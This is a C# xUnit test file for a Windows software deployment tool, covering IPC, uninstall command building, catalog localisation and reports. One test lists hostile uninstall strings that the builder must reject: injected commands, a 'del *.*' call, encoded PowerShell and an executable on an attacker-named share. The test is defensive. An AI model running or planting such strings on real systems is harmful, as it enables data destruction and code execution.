using System.Security.Cryptography;
using RolloutBay.Application.Configuration;
using RolloutBay.Application.Deployment;
using RolloutBay.Application.Reporting;
using RolloutBay.Domain.Abstractions;
using RolloutBay.Domain.Enums;
using RolloutBay.Domain.Models;
using RolloutBay.Infrastructure.Detection;
using RolloutBay.Infrastructure.Diagnostics;
using RolloutBay.Infrastructure.Execution;
using RolloutBay.Infrastructure.Ipc;
using RolloutBay.Infrastructure.Security;
using RolloutBay.Infrastructure.Sources;
using Xunit;

namespace RolloutBay.Infrastructure.Tests;

public sealed class V5EntraUninstallAndUxTests
{
    [Fact]
    public void ProcessIdentityInspector_ResolvesCurrentProcessUserSid()
    {
        if (!OperatingSystem.IsWindows()) return;

        var sid = ProcessIdentityInspector.TryGetProcessUserSid(System.Environment.ProcessId);
        Assert.NotNull(sid);
        Assert.StartsWith("S-1-", sid.Value, StringComparison.Ordinal);
    }

    [Fact]
    public async Task NamedPipeIpc_SupportsCallerSidAcl_AndUninstallOperation()
    {
        var sessionId = Guid.NewGuid();
        var pipeName = "RolloutBay-EntraOTS-" + Guid.NewGuid().ToString("N");
        var nonce = Convert.ToHexStringLower(RandomNumberGenerator.GetBytes(32));
        var currentPid = System.Environment.ProcessId;
        var callerSid = ProcessIdentityInspector.TryGetProcessUserSid(currentPid);

        var server = new NamedPipeIpcServer(pipeName, sessionId, nonce, expectedClientPid: currentPid, allowedCallerSid: callerSid);
        var client = new NamedPipeIpcClient();

        WorkerBatchOperation? receivedOp = null;

        var serverTask = server.ServeSingleSessionAsync(async (req, emit, _, _) =>
        {
            receivedOp = req.Operation;
            await emit(new InstallOutcome(
                "google-chrome", "Google Chrome", "159.0", InstallStatus.Succeeded, InstallMode.OfflineOnly,
                0, ErrorCategory.None, "Uninstalled via OTS UAC worker.", true, DateTimeOffset.UtcNow, DateTimeOffset.UtcNow));
        });

        var request = new IpcExecuteBatchRequest(
            sessionId,
            InstallMode.OfflineOnly,
            [new PackageDefinition { Id = "google-chrome", DisplayName = "Google Chrome", Version = "159.0" }],
            new Dictionary<string, string>(),
            Operation: WorkerBatchOperation.Uninstall);

        var outcomes = await client.ExecuteBatchAsync(pipeName, sessionId, nonce, request);
        await serverTask;

        Assert.Equal(WorkerBatchOperation.Uninstall, receivedOp);
        Assert.Single(outcomes);
        Assert.Equal(InstallStatus.Succeeded, outcomes[0].Status);
    }

    [Fact]
    public void UninstallCommandBuilder_BuildsSafePlans_AndBlocksInjectionAttempts()
    {
        // 1. MSI ProductCode
        var msiRecord = new InstalledApplicationRecord(
            "Google Chrome", "159.0", "Google LLC", null,
            "MsiExec.exe /I{11223344-5566-7788-99AA-BBCCDDEEFF00}",
            true, "{11223344-5566-7788-99AA-BBCCDDEEFF00}", false);
        var msiPlan = UninstallCommandBuilder.Build(msiRecord);
        Assert.NotNull(msiPlan);
        Assert.EndsWith("msiexec.exe", msiPlan.FileName, StringComparison.OrdinalIgnoreCase);
        Assert.Contains("/x", msiPlan.Arguments);
        Assert.Contains("{11223344-5566-7788-99AA-BBCCDDEEFF00}", msiPlan.Arguments);
        Assert.Contains("/qn", msiPlan.Arguments);

        // 2. Unquoted EXE with spaces (Firefox helper.exe)
        var firefoxRecord = new InstalledApplicationRecord(
            "Mozilla Firefox ESR (x64 tr)", "153.9.0", "Mozilla", null,
            @"C:\Program Files\Mozilla Firefox\uninstall\helper.exe",
            false, null, false);
        var ffPlan = UninstallCommandBuilder.Build(firefoxRecord);
        Assert.NotNull(ffPlan);
        Assert.Equal(@"C:\Program Files\Mozilla Firefox\uninstall\helper.exe", ffPlan.FileName);
        Assert.Contains("/S", ffPlan.Arguments);

        // 3. Inno Setup unins000.exe
        var innoRecord = new InstalledApplicationRecord(
            "Custom Tool", "1.0", "Vendor", null,
            "\"C:\\Program Files\\Tool\\unins000.exe\"",
            false, null, false);
        var innoPlan = UninstallCommandBuilder.Build(innoRecord);
        Assert.NotNull(innoPlan);
        Assert.Contains("/VERYSILENT", innoPlan.Arguments);
        Assert.Contains("/NORESTART", innoPlan.Arguments);

        // 4. Security: Shell metacharacter injection & living-off-the-land binaries MUST be rejected!
        var maliciousCases = new[]
        {
            new InstalledApplicationRecord("Evil1", "1.0", null, null, @"C:\Tools\uninst.exe & calc.exe", false, null, false),
            new InstalledApplicationRecord("Evil2", "1.0", null, null, @"C:\Tools\uninst.exe | whoami", false, null, false),
            new InstalledApplicationRecord("Evil3", "1.0", null, null, @"C:\Windows\System32\cmd.exe /c del *.*", false, null, false),
            new InstalledApplicationRecord("Evil4", "1.0", null, null, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -enc AAAA", false, null, false),
            new InstalledApplicationRecord("Evil5", "1.0", null, null, @"\\attacker.local\share\evil.exe /S", false, null, false),
            new InstalledApplicationRecord("Evil6", "1.0", null, null, null, false, null, true, "BadApp;Start-Process calc")
        };

        foreach (var bad in maliciousCases)
        {
            Assert.Null(UninstallCommandBuilder.Build(bad));
        }
    }

    [Fact]
    public void OnlineCatalog_AutoLocalizesLibreOfficeAndFirefox_AndUsesWildcardDetection()
    {
        var entries = WinGetCatalogSearchService.GetCuratedOfficeDatabase();

        foreach (var entry in entries)
        {
            var trPkg = WinGetCatalogSearchService.ToPackageDefinition(entry, "tr-TR");
            Assert.NotNull(trPkg.Detection);
            Assert.True(
                // "Git*" would also find GitHub CLI; a name without "*" is compared by whole words.
                trPkg.Detection.Target.EndsWith('*') || entry.WingetId == "Git.Git" || AppxPackageFinder.IsFamilyName(trPkg.Detection.Target),
                trPkg.Detection.Target);
        }

        var libre = entries.Single(e => e.WingetId == "TheDocumentFoundation.LibreOffice");
        var libreTr = WinGetCatalogSearchService.ToPackageDefinition(libre, "tr-TR");
        var libreEn = WinGetCatalogSearchService.ToPackageDefinition(libre, "en-US");

        Assert.Contains("UI_LANGS=tr,en_US", libreTr.SilentArguments);
        Assert.Contains("UI_LANGS=en_US", libreEn.SilentArguments);
        Assert.True(InstalledSoftwareDetector.MatchesWildcard("Mozilla Firefox ESR (x64 tr)", "Mozilla Firefox*"));
        Assert.True(InstalledSoftwareDetector.MatchesWildcard("LibreOffice 26.8.3.1", "LibreOffice*"));
        Assert.Equal("Mozilla Firefox", InstalledSoftwareDetector.NormalizeDisplayNameForLookup("Mozilla Firefox ESR (x64 MSI) [Türkçe]"));
    }

    [Fact]
    public async Task WinGetInstallerAdapter_NeverRequiresALocale()
    {
        ProcessExecutionRequest? captured = null;
        var runner = new InlineProcessRunner(req =>
        {
            captured = req;
            return new ProcessExecutionResult(0, false, string.Empty, string.Empty, TimeSpan.FromMilliseconds(5));
        });

        var adapter = new WinGetInstallerAdapter(runner);
        var pkg = new PackageDefinition
        {
            Id = "test-wg",
            DisplayName = "Test App",
            InstallerType = InstallerType.WinGet,
            Source = new PackageSource { WingetId = "Mozilla.Firefox.ESR" }
        };

        var outcome = await adapter.InstallAsync(pkg, string.Empty, InstallMode.OnlineOnly);
        Assert.Equal(InstallStatus.Succeeded, outcome.Status);
        Assert.NotNull(captured);
        Assert.DoesNotContain("--locale", captured.Arguments);
    }

    [Fact]
    public async Task DeploymentOrchestrator_StreamsElevatedBatchProgressLive_WithoutDuplicates()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"rb-stream-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        try
        {
            var f1 = Path.Combine(tempDir, "a.msi");
            var f2 = Path.Combine(tempDir, "b.msi");
            await File.WriteAllTextAsync(f1, "msi-a");
            await File.WriteAllTextAsync(f2, "msi-b");

            var catalog = new List<PackageDefinition>
            {
                new() { Id = "app-a", DisplayName = "App A", Scope = InstallScope.PerMachine, RequiresElevation = true, InstallerType = InstallerType.Msi, Source = new PackageSource { RelativePath = "a.msi", OfflineSupported = true } },
                new() { Id = "app-b", DisplayName = "App B", Scope = InstallScope.PerMachine, RequiresElevation = true, InstallerType = InstallerType.Msi, Source = new PackageSource { RelativePath = "b.msi", OfflineSupported = true } }
            };

            var settings = new AppSettings
            {
                LocalCacheDirectory = Path.Combine(tempDir, "cache"),
                RequireSha256Verification = false,
                RequireAuthenticodeSignature = false,
                SourceLocations = [new SourceLocationConfig { Name = "Local", Path = tempDir, Enabled = true, Priority = 1 }]
            };

            var streamedOrder = new List<string>();
            var progress = new SyncProgress<InstallOutcome>(o => streamedOrder.Add(o.PackageId));

            using var logger = new JsonlStructuredLogger(Path.Combine(tempDir, "logs"));
            using var downloader = new SecureHttpDownloader();
            var orch = new DeploymentOrchestrator(
                new StubEnv(),
                new StubDetector(),
                new SourceSyncService(),
                downloader,
                new StreamingPrivilegeExecutor(),
                new Sha256IntegrityVerifier(),
                new AuthenticodeVerifier(),
                sid => new StagingManager(sid, Path.Combine(tempDir, "staging"), enforceAdminOnlyAcl: false),
                _ => throw new InvalidOperationException("Not used"),
                logger);

            var summary = await orch.ExecuteSessionAsync(catalog, ["app-a", "app-b"], settings, InstallMode.OfflineOnly, progress);
            Assert.Equal(2, summary.Outcomes.Count);
            Assert.Equal(["app-a", "app-b"], streamedOrder);
        }
        finally
        {
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void SessionReportBuilder_LocalizesTurkishMarkdownAndHtml()
    {
        var summary = new InstallSessionSummary(
            Guid.NewGuid(), "ENTRA-PC-01", @"AzureAD\Deniz", InstallMode.HybridOfflineFirst,
            DateTimeOffset.UtcNow.AddSeconds(-3), DateTimeOffset.UtcNow,
            [
                new InstallOutcome("chrome", "Google Chrome", "159.0", InstallStatus.SucceededRebootRequired,
                    InstallMode.HybridOfflineFirst, 3010, ErrorCategory.None, "Kurulum tamamlandı", true,
                    DateTimeOffset.UtcNow.AddSeconds(-2), DateTimeOffset.UtcNow)
            ]);

        var md = SessionReportBuilder.BuildMarkdown(summary, "tr-TR");
        var html = SessionReportBuilder.BuildHtml(summary, "tr-TR");

        Assert.Contains("# RolloutBay Kurulum Oturumu Raporu", md, StringComparison.Ordinal);
        Assert.Contains("Yeniden Başlatma Önerilir: **Evet**", md, StringComparison.Ordinal);
        Assert.Contains("Başarılı (Yeniden Başlatma)", md, StringComparison.Ordinal);
        Assert.Contains("<html lang=\"tr\">", html, StringComparison.Ordinal);
        Assert.Contains("RolloutBay Kurulum Oturumu Raporu", html, StringComparison.Ordinal);
    }

    private sealed class InlineProcessRunner(Func<ProcessExecutionRequest, ProcessExecutionResult> fn) : IProcessRunner
    {
        public Task<ProcessExecutionResult> RunAsync(ProcessExecutionRequest request, CancellationToken cancellationToken = default) =>
            Task.FromResult(fn(request));
    }

    private sealed class StubEnv : ISystemEnvironmentProvider
    {
        public SystemEnvironmentSnapshot GetEnvironment() =>
            new("ENTRA-01", @"AzureAD\User", "Windows 11", new Version(10, 0, 26100), "x64", false, "EntraIdJoined");
    }

    private sealed class StubDetector : IInstalledSoftwareDetector
    {
        public SoftwareDetectionResult Detect(DetectionRule rule) => new(false, null, "Not installed");
    }

    private sealed class StreamingPrivilegeExecutor : IPrivilegeExecutor
    {
        public Task<IReadOnlyList<InstallOutcome>> ExecuteElevatedBatchAsync(
            Guid sessionId,
            IReadOnlyList<PackageDefinition> orderedPackages,
            IReadOnlyDictionary<string, string> verifiedPackagePaths,
            InstallMode mode,
            IProgress<InstallOutcome>? progress = null,
            IProgress<InstallActivity>? activity = null,
            CancellationToken cancellationToken = default)
        {
            var list = new List<InstallOutcome>();
            foreach (var p in orderedPackages)
            {
                var outcome = new InstallOutcome(p.Id, p.DisplayName, p.Version, InstallStatus.Succeeded, mode, 0, ErrorCategory.None, "OK", true, DateTimeOffset.UtcNow, DateTimeOffset.UtcNow);
                list.Add(outcome);
                progress?.Report(outcome);
            }

            return Task.FromResult<IReadOnlyList<InstallOutcome>>(list);
        }
    }

    private sealed class SyncProgress<T>(Action<T> cb) : IProgress<T>
    {
        public void Report(T value) => cb(value);
    }
}
